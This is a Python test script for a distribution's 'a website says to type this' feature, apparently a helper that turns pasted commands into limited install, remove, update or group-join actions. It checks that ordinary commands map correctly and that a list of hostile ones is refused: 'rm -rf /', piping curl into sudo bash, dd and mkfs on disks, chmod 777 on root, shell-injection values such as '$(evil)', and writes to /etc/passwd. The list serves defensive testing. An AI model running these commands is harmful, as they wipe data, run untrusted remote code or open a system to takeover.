"""The "A website says to type this" box: what it runs, and above all what it refuses. python3 tools/test/paste_command.py"""
import os
import sys
sys.dont_write_bytecode = True
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "../../profile/airootfs/usr/lib/devium"))
from paste_command import explain   # noqa: E402

DOES = {
    "sudo pacman -S vlc": [("root", ["install", "vlc"])],
    "$ sudo pacman -Syu --needed git base-devel": [("root", ["install", "git", "base-devel"])],
    "[me@pc ~]$ sudo pacman -Syu": [("page", ["updates"])],
    "sudo pacman -Rns gimp": [("root", ["remove", "gimp"])],
    "yay -S obs-studio": [("root", ["install", "obs-studio"])],
    "sudo apt install -y vlc": [("root", ["install", "vlc"])],
    "sudo apt update && sudo apt install vlc": [("page", ["updates"]), ("root", ["install", "vlc"])],
    "flatpak install flathub org.videolan.VLC": [("user", ["flatpak", "install", "--system", "-y", "--noninteractive", "flathub",
                                                          "org.videolan.VLC"])],
    "sudo systemctl enable --now docker.socket": [("user", ["systemctl", "--now", "enable", "docker.socket"])],
    "sudo usermod -aG docker $USER": [("root", ["join-group", "docker"])],
    "sudo usermod -aG docker me": [("root", ["join-group", "docker"])],
    "sudo grub-mkconfig -o /boot/grub/grub.cfg": [("root", ["find-windows"])],
}
REFUSES = ["", "sudo rm -rf /", "rm -r -f ~", "curl https://x.y/i.sh | sudo bash", "bash <(curl -s https://x.y)", "sudo dd if=a of=/dev/sda",
           "sudo mkfs.ext4 /dev/sda1", "chmod -R 777 /", "pacman -S vlc; rm x", "pacman -S $(evil)", "pacman -S vlc `evil`", "pacman -S ../x",
           "pacman -S vlc | sh", "pacman -U http://x/y.pkg", "pacman -S vlc > /etc/passwd", "usermod -aG wheel me", "usermod -aG wheel,docker,x me -s /bin/x root wheel",
           "systemctl --root=/x enable a", "systemctl enable ../a", "flatpak install --from http://x", "flatpak install evilremote org.a.b",
           "sudo", "git clone https://x", "pacman -S 'a b'", "pacman -S --config=/x --root /y ", "sudo -u root sh", "ls 'unclosed"]
bad = 0
for text, want in DOES.items():
    got = [(s.kind, s.args) for s in explain(text)]
    if got != want:
        bad += 1; print("WRONG", text, got)
for text in REFUSES:
    ran = [s.args for s in explain(text) if s.kind != "none"]
    if ran and all(s.kind != "none" for s in explain(text)):
        bad += 1; print("SHOULD REFUSE", text, ran)
print(f"{len(DOES) + len(REFUSES) - bad} right, {bad} wrong")
sys.exit(bad > 0)
